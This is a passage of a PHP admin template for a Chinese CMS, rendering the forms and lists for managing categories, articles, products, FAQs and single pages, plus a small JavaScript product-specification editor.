          <input type="hidden" name="id" value="<?php echo $editCat['id'] ?? 0; ?>">
          <div class="grid3">
            <div class="field"><label class="f">站点 ID</label><input type="text" name="site_id" value="<?php echo h($editCat['site_id'] ?? 1); ?>"></div>
            <div class="field"><label class="f">上级栏目 ID（0=顶级）</label><input type="text" name="parent_id" value="<?php echo h($editCat['parent_id'] ?? 0); ?>"></div>
            <div class="field"><label class="f">类型（决定栏目前台形态与后台管理入口）</label><select name="type">
              <?php foreach (cms_cat_types() as $tv => $tl): ?>
              <option value="<?php echo $tv; ?>" <?php echo (!empty($editCat) && $editCat['type'] === $tv) ? 'selected' : ''; ?>><?php echo $tv; ?>（<?php echo $tl; ?>）</option><?php endforeach; ?></select></div>
          </div>
          <div class="grid2">
            <div class="field"><label class="f">栏目名称（会显示在网站顶部导航）</label><input type="text" name="name" value="<?php echo h($editCat['name'] ?? ''); ?>" placeholder="如：行业资讯"></div>
            <?php // v5.28.17：栏目英文名称（双语模式 /en 下展示，留空则回退中文栏目名）；也可在「设置→一键翻译」批量机翻 ?>
            <div class="field"><label class="f">英文名称 name_en（/en 模式展示，留空回退中文）</label><input type="text" name="name_en" value="<?php echo h($editCat['name_en'] ?? ''); ?>" placeholder="如 Industry News"></div>
            <div class="field"><label class="f">路径名 slug（导航栏目页 /xxx 的 xxx）</label><input type="text" name="slug" value="<?php echo h($editCat['slug'] ?? ''); ?>" placeholder="如 news"></div>
          </div>
          <div class="grid2">
            <div class="field"><label class="f">导航排序（数字越小越靠前，默认 0）</label><input type="number" name="sort_order" value="<?php echo intval($editCat['sort_order'] ?? 0); ?>"></div>
          </div>
          <p class="muted"><b>路径说明：</b>栏目页地址是 <code>/路径名</code>（如 <code>/news</code>）；内容详情页地址是 <code>/路径名/ID.html</code>（如 <code>/news/3.html</code>）；单页地址是 <code>/p/路径名.html</code>；未选栏目时回退 <code>/news/ID.html</code>。前台顶部导航自动取这里创建的所有栏目。</p>
          <div class="card" style="background:#f8fafc;box-shadow:none">
            <h4 style="margin:0 0 10px">各类型对应的后台入口与前台形态</h4>
            <table><thead><tr><th>类型</th><th>后台管理入口</th><th>前台栏目页</th><th>前台详情页</th></tr></thead><tbody>
              <tr><td><span class="badge t-news">news（文章）</span></td><td>文章 → 管理文章</td><td>文章列表（标题+摘要+日期）</td><td>图文详情 + 相关文章 + 上下篇</td></tr>
              <tr><td><span class="badge t-product">product（产品）</span></td><td>产品 → 产品管理</td><td>产品墙（主图+价格）</td><td>产品详情（图集/价格/规格参数/立即咨询）</td></tr>
              <tr><td><span class="badge t-faq">faq（问答）</span></td><td>问答 → 问答管理</td><td>问答列表（可展开答案）</td><td>问答详情（含 FAQ 结构化数据）</td></tr>
              <tr><td><span class="badge t-page">page（单页）</span></td><td>单页 → 单页管理</td><td colspan="2">栏目页直接显示该单页正文（如「关于我们」），无列表</td></tr>
            </tbody></table>
          </div>
          <button class="btn btn-primary" name="save_cat" value="1">保存</button>
          <a class="btn btn-line" href="admin.php?page=categories">返回列表</a>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'articles'): ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">文章管理 <span class="muted" style="font-weight:500">（共 <?php echo $articlesTotal; ?> 篇）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'articles']); ?>
            <a class="btn btn-primary" href="admin.php?page=article-edit">＋ 添加文章</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>站点</th><th>类型</th><th>标题</th><th title="后台显示真实入库时间；灰色小字为前台展示用的节律时间">入库时间 / 前台展示</th><th>状态</th><th>爬虫记录</th><th>EN</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($articles as $a): ?><tr>
          <td><?php echo $a['id']; ?></td><td><?php echo h($a['site_name']); ?></td>
          <td><span class="badge t-<?php echo h($a['type'] ?: 'news'); ?>"><?php echo h(cms_type_label($a['type'] ?: 'news')); ?></span></td>
          <td><?php echo h($a['title']); ?><?php echo !empty($a['pinned']) ? ' <span class="badge publish" title="置顶">置顶</span>' : ''; ?></td>
          <td style="white-space:nowrap"><?php echo h($a['created_at'] ?? ''); ?>
            <?php $__pt = trim((string)($a['published_at'] ?? '')); ?>
            <?php if ($__pt !== '' && $__pt !== (string)($a['created_at'] ?? '')): ?>
              <div class="muted" style="font-size:11px;line-height:1.4">前台 <?php echo h(substr($__pt, 0, 16)); ?></div>
            <?php elseif ($__pt === ''): ?>
              <div class="muted" style="font-size:11px;line-height:1.4" title="2026-11-06 前导入的文章未单独记录入库时间，此值为当时的展示时间">旧数据</div>
            <?php endif; ?></td>
          <td><span class="badge <?php echo $a['status']==='publish'?'publish':'draft'; ?>"><?php echo $a['status']==='publish'?'已发布':'草稿'; ?></span></td>
          <td><?php echo !empty($a['indexed']) ? '<span class="badge publish" title="搜索引擎蜘蛛已爬取过该文章详情页">已爬取</span>' : '<span class="muted" title="暂无搜索引擎蜘蛛爬取记录">未爬取</span>'; ?></td>
          <td><?php
            // v2026.09.29：英文翻译状态一目了然（已翻 / 跳过 / 未翻），不用再到翻译设置里猜
            $__ten = trim((string)($a['title_en'] ?? ''));
            if ($__ten === '') echo '<span class="muted" title="英文内容未翻译：英文模式下该篇回退显示中文">未翻</span>';
            elseif ($__ten === (string)$a['title']) echo '<span class="badge draft" title="机翻时失败被跳过（英文模式仍回退中文），可在「系统参数 → 多语言设置」重新补翻">跳过</span>';
            else echo '<span class="badge publish" title="英文标题/摘要/正文已翻译入库">已翻</span>';
          ?></td>
          <td class="row-actions">
            <?php if ($a['url']): ?><a href="<?php echo h($a['url']); ?>" target="_blank">查看</a><?php endif; ?>
            <a href="admin.php?page=article-edit&id=<?php echo $a['id']; ?>">编辑</a>
            <a href="admin.php?pin_article=<?php echo $a['id']; ?>&back=articles&csrf=<?php echo csrf_token(); ?>"><?php echo !empty($a['pinned']) ? '取消置顶' : '置顶'; ?></a>
            <a href="admin.php?del_article=<?php echo $a['id']; ?>&back=articles&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除？')" style="color:#ef4444">删除</a></td>
        </tr><?php endforeach; ?>
        <?php if (empty($articles)): ?><tr><td colspan="9" class="muted" style="text-align:center;padding:26px">还没有文章，点右上角「＋ 添加文章」开始吧</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($articlesTotal > $aPer): ?><?php echo dk_pager($aPg, $aPages, $articlesTotal, $aOff, $aPer, 'ap', 'page=articles', ['perKey' => 'aper', 'q' => $q, 'unit' => '篇']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'article-edit'): ?>
      <form method="post" onsubmit="document.getElementById('dkContent').value=document.getElementById('dkEditor').innerHTML;"><?php echo csrf_field(); ?>
      <input type="hidden" name="id" value="<?php echo $edit['id'] ?? 0; ?>">
      <input type="hidden" name="type" value="news">
      <div class="ae-layout">
        <div class="ae-main">
          <div class="card">
            <h3><?php echo $edit ? '编辑文章' : '添加文章'; ?></h3>
            <div class="field"><label class="f">文章标题</label>
              <input type="text" name="title" value="<?php echo h($edit['title'] ?? ''); ?>" placeholder="请输入标题" required></div>
            <?php dk_editor_field($edit, '正文'); ?>
          </div>
        </div>
        <div class="ae-side">
          <div class="card">
            <h3>发布设置</h3>
            <div class="field"><label class="f">所属站点（可不选；站点多时用搜索框查找）</label>
              <input type="text" class="dk-site-search" placeholder="输入站点名称 / 路径 / ID 搜索…" autocomplete="off" style="margin-bottom:6px">
              <select name="site_id">
                <option value="0" <?php echo empty($edit) ? 'selected' : ''; ?>>全部站点（只在主站存一份，全站共享显示）</option>
                <?php if (!empty($edit) && intval($edit['site_id']) > 0): $__cs = cms_site_by_id(intval($edit['site_id'])); if ($__cs): ?><option value="<?php echo intval($__cs['id']); ?>" selected><?php echo h($__cs['name']); ?> (#<?php echo intval($__cs['id']); ?>)</option><?php endif; endif; ?>
              </select></div>
            <div class="field"><label class="f">所属栏目（文章类型的栏目）</label><select name="category_id">
              <option value="0">— 不选 —</option>
              <?php foreach ($cats as $c): if ($c['type'] !== 'news') continue; ?><option value="<?php echo $c['id']; ?>" <?php echo (!empty($edit) && intval($edit['category_id'])===intval($c['id']))?'selected':''; ?>><?php echo h($c['name']); ?>（<?php echo h(cms_type_label($c['type'])); ?> · #<?php echo $c['id']; ?>）</option><?php endforeach; ?>
            </select></div>
            <div class="field"><label class="f">状态</label><select name="status">
              <option value="publish" <?php echo (empty($edit) || $edit['status']==='publish')?'selected':''; ?>>发布</option>
              <option value="draft" <?php echo (!empty($edit) && $edit['status']==='draft')?'selected':''; ?>>草稿</option>
            </select></div>
            <div class="field"><label class="f" style="display:flex;align-items:center;gap:8px;cursor:pointer"><input type="checkbox" name="pinned" value="1" <?php echo !empty($edit['pinned'])?'checked':''; ?>> 置顶显示（文章列表最前）</label></div>
            <div class="field"><label class="f">摘要 / SEO 描述</label>
              <textarea name="summary" rows="3"><?php echo h($edit['summary'] ?? ''); ?></textarea></div>
            <?php if (cms_lang_enabled() !== 'zh'): ?>
            <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:12px;margin-top:12px">
              <label class="f">🌐 英文标题（Title EN，留空 = 英文模式回退中文标题）</label>
              <input type="text" name="title_en" value="<?php echo h($edit['title_en'] ?? ''); ?>" placeholder="English title">
            </div>
            <div class="field">
              <label class="f">🌐 英文摘要（Summary EN）</label>
              <textarea name="summary_en" rows="2"><?php echo h($edit['summary_en'] ?? ''); ?></textarea>
            </div>
            <div class="field">
              <label class="f">🌐 英文正文（Content EN，支持 HTML；留空 = 回退中文正文）</label>
              <textarea name="content_en" rows="6" style="font-family:Consolas,monospace;font-size:12px"><?php echo h($edit['content_en'] ?? ''); ?></textarea>
            </div>
            <?php endif; ?>
            <div class="field"><label class="f">关键词（逗号分隔）</label>
              <input type="text" name="keywords" value="<?php echo h(($edit && $edit['keywords']) ? implode(',', json_decode($edit['keywords'], true) ?: []) : ''); ?>"></div>
            <div class="field"><label class="f">封面图 URL</label>
              <div style="display:flex;gap:8px;align-items:center">
                <input type="text" name="cover" value="<?php echo h($edit['cover'] ?? ''); ?>">
                <button type="button" class="btn btn-line btn-sm" style="flex:0 0 auto" onclick="dkMatPick('input[name=cover]')">🗂 选图</button>
              </div></div>
          </div>
        </div>
      </div>
      <div class="ae-actions">
        <button class="btn btn-primary" name="save_article" value="1">保存文章</button>
        <a class="btn btn-line" href="admin.php?page=articles">返回列表</a>
      </div>
      </form>
      <?php dk_editor_script(); ?>
    <?php endif; ?>

    <?php if ($page === 'products'): ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">产品已保存。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">产品管理 <span class="muted" style="font-weight:500">（共 <?php echo $prodTotal; ?> 个）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'products']); ?>
            <a class="btn btn-primary" href="admin.php?page=product-edit">＋ 新建产品</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>站点</th><th>产品图</th><th>产品名称</th><th>价格</th><th>所属栏目</th><th>状态</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($products as $p): $pex = cms_extra_arr($p['extra'] ?? ''); ?>
        <tr>
          <td><?php echo $p['id']; ?></td><td><?php echo h($p['site_name']); ?></td>
          <td><?php $pc = trim((string)($p['cover'] ?? '')); if ($pc === '') { $pgal = cms_gallery_urls($pex['gallery'] ?? ''); $pc = $pgal[0] ?? ''; } echo $pc !== '' ? '<img src="' . h($pc) . '" style="width:44px;height:44px;object-fit:cover;border-radius:8px" alt="">' : '<span class="muted">—</span>'; ?></td>
          <td><?php echo h($p['title']); ?><?php echo !empty($p['pinned']) ? ' <span class="badge publish">置顶</span>' : ''; ?></td>
          <td><?php echo trim((string)($pex['price'] ?? '')) !== '' ? cms_price_html($pex['price'] ?? '', $pex['unit'] ?? '') : '<span class="muted">未填</span>'; ?></td>
          <td><?php echo h($p['cat_name'] ?: '—'); ?></td>
          <td><a class="dk-switch <?php echo $p['status']==='publish'?'on':''; ?>" href="admin.php?toggle_art=<?php echo $p['id']; ?>&back=products&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('<?php echo $p['status']==='publish'?'确认停用该产品？停用后前台立即隐藏，可随时再启用。':'确认启用该产品？'; ?>')" title="<?php echo $p['status']==='publish'?'启用中，点击停用':'已停用，点击启用'; ?>"><span class="knob"></span></a></td>
          <td class="row-actions">
            <?php if ($p['url']): ?><a href="<?php echo h($p['url']); ?>" target="_blank">查看</a><?php endif; ?>
            <a href="admin.php?page=product-edit&id=<?php echo $p['id']; ?>">编辑</a>
            <a href="admin.php?pin_article=<?php echo $p['id']; ?>&back=products&csrf=<?php echo csrf_token(); ?>"><?php echo !empty($p['pinned']) ? '取消置顶' : '置顶'; ?></a>
            <a href="admin.php?del_article=<?php echo $p['id']; ?>&back=products&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除该产品？')" style="color:#ef4444">删除</a></td>
        </tr><?php endforeach; ?>
        <?php if (empty($products)): ?><tr><td colspan="8" class="muted" style="text-align:center;padding:26px">还没有产品，点右上角「＋ 新建产品」开始吧</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($prodTotal > $pPer): ?><?php echo dk_pager($pPg, $pPages, $prodTotal, $pOff, $pPer, 'pp', 'page=products', ['perKey' => 'pper', 'q' => $q, 'unit' => '个']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'product-edit'): $pex = cms_extra_arr($edit['extra'] ?? ''); ?>
      <form method="post" onsubmit="document.getElementById('dkContent').value=document.getElementById('dkEditor').innerHTML; if(window.dkSpecsSync)dkSpecsSync();"><?php echo csrf_field(); ?>
      <input type="hidden" name="id" value="<?php echo $edit['id'] ?? 0; ?>">
      <input type="hidden" name="type" value="product">
      <div class="ae-layout">
        <div class="ae-main">
          <div class="card">
            <h3><?php echo $edit ? '编辑产品' : '新建产品'; ?></h3>
            <div class="grid2">
              <div class="field"><label class="f">产品名称</label>
                <input type="text" name="title" value="<?php echo h($edit['title'] ?? ''); ?>" placeholder="如：不锈钢法兰 DN50" required></div>
              <div class="field"><label class="f">所属栏目（产品类型）</label><select name="category_id">
                <option value="0">— 不选 —</option>
                <?php $pCats = array_values(array_filter($cats, function ($c) { return $c['type'] === 'product'; })); ?>
                <?php foreach ($pCats as $c): ?><option value="<?php echo $c['id']; ?>" <?php echo (!empty($edit) && intval($edit['category_id'])===intval($c['id']))?'selected':''; ?>><?php echo h($c['name']); ?>（#<?php echo $c['id']; ?>）</option><?php endforeach; ?>
              </select></div>
            </div>
            <div class="grid3">
              <div class="field"><label class="f">产品价格（数字即可）</label>
                <input type="text" name="price" value="<?php echo h($pex['price'] ?? ''); ?>" placeholder="如：1280"></div>
              <div class="field"><label class="f">价格单位</label>
                <input type="text" name="unit" list="dkUnits" value="<?php echo h($pex['unit'] ?? ''); ?>" placeholder="如：元 / 美元 / 件 / 台 / ㎡">
                <datalist id="dkUnits">
                  <?php foreach (cms_product_units() as $u): ?><option value="<?php echo h($u); ?>"></option><?php endforeach; ?>
                </datalist></div>
              <div class="field"><label class="f">主图 URL（列表与详情首图）</label>
                <div style="display:flex;gap:8px;align-items:center">
                  <input type="text" name="cover" value="<?php echo h($edit['cover'] ?? ''); ?>" placeholder="https://...">
                  <button type="button" class="btn btn-line btn-sm" style="flex:0 0 auto" onclick="dkMatPick('input[name=cover]')">🗂 选图</button>
                </div></div>
            </div>
            <div class="field"><label class="f" style="display:flex;justify-content:space-between;align-items:center;gap:10px"><span>产品图集（每行一个图片 URL，详情页可切换）</span><button type="button" class="btn btn-line btn-sm" onclick="dkMatPick('textarea[name=gallery]')">🗂 从素材库选图</button></label>
              <textarea name="gallery" rows="3" placeholder="https://.../1.jpg"><?php echo h($pex['gallery'] ?? ''); ?></textarea></div>
            <div class="field"><label class="f">规格参数（可增删、↑↓ 调序；参数名候选来自「基本设置 → 产品参数预设」）</label>
              <datalist id="dkParamNames">
                <?php foreach (cms_product_param_names() as $pn): ?><option value="<?php echo h($pn); ?>"></option><?php endforeach; ?>
              </datalist>
              <div id="dkSpecs">
                <?php foreach (cms_specs_rows($pex['specs'] ?? '') as $sp): ?>
                <div class="spec-row">
                  <input type="text" class="s-name" list="dkParamNames" placeholder="参数名，如 材质" value="<?php echo h($sp['k']); ?>">
                  <input type="text" class="s-val" placeholder="参数值，如 304不锈钢" value="<?php echo h($sp['v']); ?>">
                  <button type="button" class="btn btn-line btn-sm" onclick="dkSpecUp(this)">↑</button>
                  <button type="button" class="btn btn-line btn-sm" onclick="dkSpecDown(this)">↓</button>
                  <button type="button" class="btn btn-line btn-sm" onclick="dkSpecDel(this)">✕</button>
                </div>
                <?php endforeach; ?>
              </div>
              <div style="margin-top:8px"><button type="button" class="btn btn-line btn-sm" onclick="dkSpecAdd()">＋ 添加参数</button></div>
              <input type="hidden" name="specs" id="dkSpecsOut" value="<?php echo h($pex['specs'] ?? ''); ?>">
              <!-- v5.28.17：英文规格参数（双语 /en 模式展示，留空回退中文规格） -->
              <div class="field" style="margin-top:8px"><label class="f">英文规格参数 specs_en（/en 模式展示，每行「参数名: 参数值」，留空回退中文）</label>
                <textarea name="specs_en" rows="4" placeholder="Material: 304 Stainless Steel&#10;Model: DN50"><?php echo h($pex['specs_en'] ?? ''); ?></textarea></div>
            </div>
            <?php dk_editor_field($edit, '产品详情'); ?>
          </div>
        </div>
        <div class="ae-side">
          <div class="card">
            <h3>发布设置</h3>
            <div class="field"><label class="f">所属站点（可不选；站点多时用搜索框查找）</label>
              <input type="text" class="dk-site-search" placeholder="输入站点名称 / 路径 / ID 搜索…" autocomplete="off" style="margin-bottom:6px">
              <select name="site_id">
                <option value="0" <?php echo empty($edit) ? 'selected' : ''; ?>>全部站点（只在主站存一份，全站共享显示）</option>
                <?php if (!empty($edit) && intval($edit['site_id']) > 0): $__cs = cms_site_by_id(intval($edit['site_id'])); if ($__cs): ?><option value="<?php echo intval($__cs['id']); ?>" selected><?php echo h($__cs['name']); ?> (#<?php echo intval($__cs['id']); ?>)</option><?php endif; endif; ?>
              </select></div>
            <div class="field"><label class="f">状态</label><select name="status">
              <option value="publish" <?php echo (empty($edit) || $edit['status']==='publish')?'selected':''; ?>>发布</option>
              <option value="draft" <?php echo (!empty($edit) && $edit['status']==='draft')?'selected':''; ?>>草稿</option>
            </select></div>
            <div class="field"><label class="f" style="display:flex;align-items:center;gap:8px;cursor:pointer"><input type="checkbox" name="pinned" value="1" <?php echo !empty($edit['pinned'])?'checked':''; ?>> 置顶推荐（产品列表最前）</label></div>
            <div class="field"><label class="f">卖点简介 / SEO 描述</label>
              <textarea name="summary" rows="3"><?php echo h($edit['summary'] ?? ''); ?></textarea></div>
            <div class="field"><label class="f">关键词（逗号分隔）</label>
              <input type="text" name="keywords" value="<?php echo h(($edit && $edit['keywords']) ? implode(',', json_decode($edit['keywords'], true) ?: []) : ''); ?>"></div>
            <p class="muted">产品前台地址：<code>/栏目路径名/ID.html</code>；详情页自带「立即咨询」按钮与产品结构化数据。</p>
          </div>
        </div>
      </div>
      <div class="ae-actions">
        <button class="btn btn-primary" name="save_article" value="1">保存产品</button>
        <a class="btn btn-line" href="admin.php?page=products">返回列表</a>
      </div>
      </form>
      <?php dk_editor_script(); ?>
      <script>
      (function () {
        var box = document.getElementById('dkSpecs');
        var out = document.getElementById('dkSpecsOut');
        if (!box || !out) return;
        function esc(s) { return (s || '').replace(/"/g, '&quot;').replace(/</g, '&lt;'); }
        function sync() {
          var lines = [];
          box.querySelectorAll('.spec-row').forEach(function (r) {
            var n = (r.querySelector('.s-name').value || '').trim();
            var v = (r.querySelector('.s-val').value || '').trim();
            if (n !== '' || v !== '') lines.push(n + ': ' + v);
          });
          out.value = lines.join('\n');
        }
        window.dkSpecsSync = sync;
        function mkRow(n, v) {
          var d = document.createElement('div');
          d.className = 'spec-row';
          d.innerHTML = '<input type="text" class="s-name" list="dkParamNames" placeholder="参数名，如 材质" value="' + esc(n) + '">'
            + '<input type="text" class="s-val" placeholder="参数值，如 304不锈钢" value="' + esc(v) + '">'
            + '<button type="button" class="btn btn-line btn-sm" onclick="dkSpecUp(this)">↑</button>'
            + '<button type="button" class="btn btn-line btn-sm" onclick="dkSpecDown(this)">↓</button>'
            + '<button type="button" class="btn btn-line btn-sm" onclick="dkSpecDel(this)">✕</button>';
          return d;
        }
        window.dkSpecAdd = function () {
          box.appendChild(mkRow('', '')); sync();
          var last = box.lastElementChild; if (last) last.querySelector('.s-name').focus();
        };
        window.dkSpecDel = function (b) { var r = b.closest('.spec-row'); if (r) { r.remove(); sync(); } };
        window.dkSpecUp = function (b) { var r = b.closest('.spec-row'); if (r && r.previousElementSibling) { box.insertBefore(r, r.previousElementSibling); sync(); } };
        window.dkSpecDown = function (b) { var r = b.closest('.spec-row'); if (r && r.nextElementSibling) { box.insertBefore(r.nextElementSibling, r); sync(); } };
        box.addEventListener('input', sync);
        sync();
      })();
      </script>
    <?php endif; ?>

    <?php if ($page === 'faqs'): ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">问答已保存。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">问答管理 <span class="muted" style="font-weight:500">（共 <?php echo $faqTotal; ?> 条）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'faqs']); ?>
            <a class="btn btn-primary" href="admin.php?page=faq-edit">＋ 新建问答</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>站点</th><th>问题</th><th>答案摘要</th><th>所属栏目</th><th>状态</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($faqs as $f): ?>
        <tr>
          <td><?php echo $f['id']; ?></td><td><?php echo h($f['site_name']); ?></td>
          <td><?php echo h($f['title']); ?><?php echo !empty($f['pinned']) ? ' <span class="badge publish">置顶</span>' : ''; ?></td>
          <td><?php echo h(mb_substr(trim((string)$f['summary']), 0, 40)); ?></td>
          <td><?php echo h($f['cat_name'] ?: '—'); ?></td>
          <td><span class="badge <?php echo $f['status']==='publish'?'publish':'draft'; ?>"><?php echo $f['status']==='publish'?'已发布':'草稿'; ?></span></td>
          <td class="row-actions">
            <?php if ($f['url']): ?><a href="<?php echo h($f['url']); ?>" target="_blank">查看</a><?php endif; ?>
            <a href="admin.php?page=faq-edit&id=<?php echo $f['id']; ?>">编辑</a>
            <a href="admin.php?pin_article=<?php echo $f['id']; ?>&back=faqs&csrf=<?php echo csrf_token(); ?>"><?php echo !empty($f['pinned']) ? '取消置顶' : '置顶'; ?></a>
            <a href="admin.php?del_article=<?php echo $f['id']; ?>&back=faqs&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除该问答？')" style="color:#ef4444">删除</a></td>
        </tr><?php endforeach; ?>
        <?php if (empty($faqs)): ?><tr><td colspan="7" class="muted" style="text-align:center;padding:26px">还没有问答，点右上角「＋ 新建问答」开始吧</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($faqTotal > $fPer2): ?><?php echo dk_pager($fqPg, $fqPages, $faqTotal, $fqOff, $fPer2, 'fqp', 'page=faqs', ['perKey' => 'fper', 'q' => $q, 'unit' => '条']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'faq-edit'): ?>
      <form method="post" onsubmit="document.getElementById('dkContent').value=document.getElementById('dkEditor').innerHTML;"><?php echo csrf_field(); ?>
      <input type="hidden" name="id" value="<?php echo $edit['id'] ?? 0; ?>">
      <input type="hidden" name="type" value="faq">
      <div class="ae-layout">
        <div class="ae-main">
          <div class="card">
            <h3><?php echo $edit ? '编辑问答' : '新建问答'; ?></h3>
            <div class="field"><label class="f">问题（用户会搜的问题，如「你们能做定制的吗」）</label>
              <input type="text" name="title" value="<?php echo h($edit['title'] ?? ''); ?>" placeholder="请输入问题" required></div>
            <?php dk_editor_field($edit, '答案'); ?>
          </div>
        </div>
        <div class="ae-side">
          <div class="card">
            <h3>发布设置</h3>
            <div class="field"><label class="f">所属站点（可不选；站点多时用搜索框查找）</label>
              <input type="text" class="dk-site-search" placeholder="输入站点名称 / 路径 / ID 搜索…" autocomplete="off" style="margin-bottom:6px">
              <select name="site_id">
                <option value="0" <?php echo empty($edit) ? 'selected' : ''; ?>>全部站点（只在主站存一份，全站共享显示）</option>
                <?php if (!empty($edit) && intval($edit['site_id']) > 0): $__cs = cms_site_by_id(intval($edit['site_id'])); if ($__cs): ?><option value="<?php echo intval($__cs['id']); ?>" selected><?php echo h($__cs['name']); ?> (#<?php echo intval($__cs['id']); ?>)</option><?php endif; endif; ?>
              </select></div>
            <div class="field"><label class="f">所属栏目（问答类型的栏目）</label><select name="category_id">
              <option value="0">— 不选 —</option>
              <?php foreach ($cats as $c): if ($c['type'] !== 'faq') continue; ?><option value="<?php echo $c['id']; ?>" <?php echo (!empty($edit) && intval($edit['category_id'])===intval($c['id']))?'selected':''; ?>><?php echo h($c['name']); ?>（#<?php echo $c['id']; ?>）</option><?php endforeach; ?>
            </select></div>
            <div class="field"><label class="f">状态</label><select name="status">
              <option value="publish" <?php echo (empty($edit) || $edit['status']==='publish')?'selected':''; ?>>发布</option>
              <option value="draft" <?php echo (!empty($edit) && $edit['status']==='draft')?'selected':''; ?>>草稿</option>
            </select></div>
            <div class="field"><label class="f" style="display:flex;align-items:center;gap:8px;cursor:pointer"><input type="checkbox" name="pinned" value="1" <?php echo !empty($edit['pinned'])?'checked':''; ?>> 置顶显示（问答列表最前）</label></div>
            <div class="field"><label class="f">答案摘要（列表 / SEO 描述，可留空）</label>
              <textarea name="summary" rows="3"><?php echo h($edit['summary'] ?? ''); ?></textarea></div>
            <div class="field"><label class="f">关键词（逗号分隔）</label>
              <input type="text" name="keywords" value="<?php echo h(($edit && $edit['keywords']) ? implode(',', json_decode($edit['keywords'], true) ?: []) : ''); ?>"></div>
            <p class="muted">问答栏目页会自动输出 FAQ 结构化数据（FAQPage），便于搜索引擎与 AI 问答抓取。</p>
          </div>
        </div>
      </div>
      <div class="ae-actions">
        <button class="btn btn-primary" name="save_article" value="1">保存问答</button>
        <a class="btn btn-line" href="admin.php?page=faqs">返回列表</a>
      </div>
      </form>
      <?php dk_editor_script(); ?>
    <?php endif; ?>

    <?php if ($page === 'pages'): ?>
      <?php if (isset($_GET['ok'])): ?><div class="alert-ok">单页已保存。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">单页管理 <span class="muted" style="font-weight:500">（共 <?php echo $pageTotal; ?> 个）</span></h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'pages']); ?>
            <a class="btn btn-primary" href="admin.php?page=page-edit">＋ 新建单页</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>站点</th><th>页面名称</th><th>页面地址</th><th>状态</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($pages as $pg): $pge = cms_extra_arr($pg['extra'] ?? ''); ?>
        <tr>
          <td><?php echo $pg['id']; ?></td><td><?php echo h($pg['site_name']); ?></td>
          <td><?php echo h($pg['title']); ?></td>
          <td><code><?php echo h($pg['url']); ?></code></td>
          <td><span class="badge <?php echo $pg['status']==='publish'?'publish':'draft'; ?>"><?php echo $pg['status']==='publish'?'已发布':'草稿'; ?></span></td>
          <td class="row-actions">
            <?php if ($pg['url']): ?><a href="<?php echo h($pg['url']); ?>" target="_blank">查看</a><?php endif; ?>
            <a href="admin.php?page=page-edit&id=<?php echo $pg['id']; ?>">编辑</a>
            <a href="admin.php?del_article=<?php echo $pg['id']; ?>&back=pages&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除该单页？')" style="color:#ef4444">删除</a></td>
        </tr><?php endforeach; ?>
        <?php if (empty($pages)): ?><tr><td colspan="6" class="muted" style="text-align:center;padding:26px">还没有单页（如「关于我们」「联系我们」），点右上角「＋ 新建单页」开始吧</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($pageTotal > $pgPer): ?><?php echo dk_pager($pgPg, $pgPages, $pageTotal, $pgOff, $pgPer, 'gp', 'page=pages', ['perKey' => 'gper', 'q' => $q, 'unit' => '个']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'page-edit'): $pgex = cms_extra_arr($edit['extra'] ?? ''); ?>
      <form method="post" onsubmit="document.getElementById('dkContent').value=document.getElementById('dkEditor').innerHTML;"><?php echo csrf_field(); ?>
      <input type="hidden" name="id" value="<?php echo $edit['id'] ?? 0; ?>">
      <input type="hidden" name="type" value="page">
      <div class="ae-layout">
        <div class="ae-main">
          <div class="card">
            <h3><?php echo $edit ? '编辑单页' : '新建单页'; ?></h3>
            <div class="field"><label class="f">页面名称</label>
              <input type="text" name="title" id="dkPageTitle" value="<?php echo h($edit['title'] ?? ''); ?>" placeholder="如：关于我们" required></div>
            <div class="field"><label class="f">页面路径名（英文/拼音，页面地址 /p/路径名.html）</label>
              <div style="display:flex;gap:8px">
                <input type="text" name="page_slug" id="dkPageSlug" value="<?php echo h($pgex['slug'] ?? ''); ?>" placeholder="如：about" style="flex:1">
                <button type="button" class="btn btn-line" onclick="dkPageSlugAuto()">按标题生成</button>
              </div>
              <?php if (!empty($edit['url'])): ?><p class="muted" style="margin:8px 0 0">当前地址：<code><?php echo h($edit['url']); ?></code></p><?php endif; ?>
            </div>
            <?php dk_editor_field($edit, '页面内容'); ?>
          </div>
        </div>
        <div class="ae-side">
